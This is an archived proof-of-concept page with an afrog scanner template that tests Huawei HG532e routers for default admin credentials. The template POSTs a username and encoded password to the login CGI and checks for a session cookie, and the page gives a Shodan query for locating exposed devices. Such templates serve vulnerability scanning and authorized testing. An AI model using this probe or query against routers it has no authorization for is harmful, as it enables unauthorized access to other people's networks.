---
title: 'huawei-hg532e-default-login: Huawei HG532e Default Credential'
cve: ''
severity: 高危
type: ''
vendor: huawei
product: Huawei HG532e
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/huawei-hg532e-default-login.yaml
biupoc_url: https://poc.biu.life/ti/s0LpfOXasvURPOXN4FuCBHq8-YruK2vB-bUwNtM-ctwSfWU0oNAqnMctb0zzeHBc4NhjByRY8y0-4sqt9o1Kv1M6YoO6RLK-tMZF
references:
- https://router-network.com/huawei/hg532e
- https://modemly.com/Huawei-HG532e-router-setup
- https://www.hardreset.info/devices/huawei/huawei-hg532e/faq/factory-password/router-factory-password/
- https://www.cleancss.com/router-default/Huawei/HG532e
- https://portforward.com/huawei/passwords/
- https://www.192-168-1-1-ip.co/router/huawei/hg532e/2186/
- https://modem.tools/router/huawei/hg532e-vodafone
- https://en.ipshu.com/router/2451
- https://www.hardreset.info/devices/huawei/huawei-hg532e-etisalat/faq/default-password/default-huawei-password/
- https://router-network.com/huawei-router-login
---

# huawei-hg532e-default-login: Huawei HG532e Default Credential

> 数据来源：[BiuPoC](https://poc.biu.life/ti/s0LpfOXasvURPOXN4FuCBHq8-YruK2vB-bUwNtM-ctwSfWU0oNAqnMctb0zzeHBc4NhjByRY8y0-4sqt9o1Kv1M6YoO6RLK-tMZF) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Huawei HG532e
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Huawei HG532e default admin credentials were discovered.shodan: http.html:"HG532e"

## PoC

```yaml
id: huawei-hg532e-default-login

info:
  name: Huawei HG532e Default Credential
  author: pussycat0x
  severity: high
  description: |-
    Huawei HG532e default admin credentials were discovered.
    shodan: http.html:"HG532e"
  tags: default-login,huawei
  created: 2023/06/24

rules:
  r0:
    request:
      method: POST
      path: /index/login.cgi
      body: |
        Username=user&Password=MDRmODk5NmRhNzYzYjdhOTY5YjEwMjhlZTMwMDc1NjllYWYzYTYzNTQ4NmRkYWIyMTFkNTEyYzg1YjlkZjhmYg%3D%3D
    expression: response.status == 200 && response.body.ibcontains(b'<title>replace</title>') && response.headers["set-cookie"].contains('SessionID')
expression: r0()
```

独立文件：[`pocs/2025/2025_huawei-hg532e-default-login-huawei-hg532e-default-credential.yaml`](../../pocs/2025/2025_huawei-hg532e-default-login-huawei-hg532e-default-credential.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/huawei-hg532e-default-login.yaml
- https://router-network.com/huawei/hg532e
- https://modemly.com/Huawei-HG532e-router-setup
- https://www.hardreset.info/devices/huawei/huawei-hg532e/faq/factory-password/router-factory-password/
- https://www.cleancss.com/router-default/Huawei/HG532e
- https://portforward.com/huawei/passwords/
- https://www.192-168-1-1-ip.co/router/huawei/hg532e/2186/
- https://modem.tools/router/huawei/hg532e-vodafone
- https://en.ipshu.com/router/2451
- https://www.hardreset.info/devices/huawei/huawei-hg532e-etisalat/faq/default-password/default-huawei-password/
- https://router-network.com/huawei-router-login
